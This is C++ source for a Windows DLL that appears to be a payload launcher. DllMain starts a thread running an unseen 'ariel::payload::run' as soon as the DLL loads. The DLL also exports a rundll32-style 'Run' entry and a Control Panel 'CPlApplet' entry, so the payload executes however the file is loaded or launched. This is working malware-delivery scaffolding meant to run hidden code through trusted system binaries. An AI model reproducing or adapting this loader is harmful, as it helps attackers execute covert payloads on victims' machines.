#include "payload.hpp"

#include <windows.h>

#include <atomic>

namespace {

std::atomic<bool> g_started{false};
HANDLE g_done = nullptr;

DWORD WINAPI run_thread(LPVOID) {
    ariel::payload::run(0, nullptr);
    if (g_done) SetEvent(g_done);
    return 0;
}

void start_once() {
    bool expected = false;
    if (!g_started.compare_exchange_strong(expected, true)) return;
    g_done = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    const HANDLE thread = CreateThread(nullptr, 0, run_thread, nullptr, 0, nullptr);
    if (thread) CloseHandle(thread);
}

void wait_once() {
    if (g_done) WaitForSingleObject(g_done, 300000);
}

}  // namespace

BOOL WINAPI DllMain(const HINSTANCE instance, const DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(instance);
        start_once();
    }
    return TRUE;
}

extern "C" __declspec(dllexport) void CALLBACK Run(HWND, HINSTANCE, LPSTR, int) {
    start_once();
    wait_once();
}

extern "C" __declspec(dllexport) LONG WINAPI CPlApplet(HWND, UINT, LPARAM, LPARAM) {
    start_once();
    wait_once();
    return 0;
}
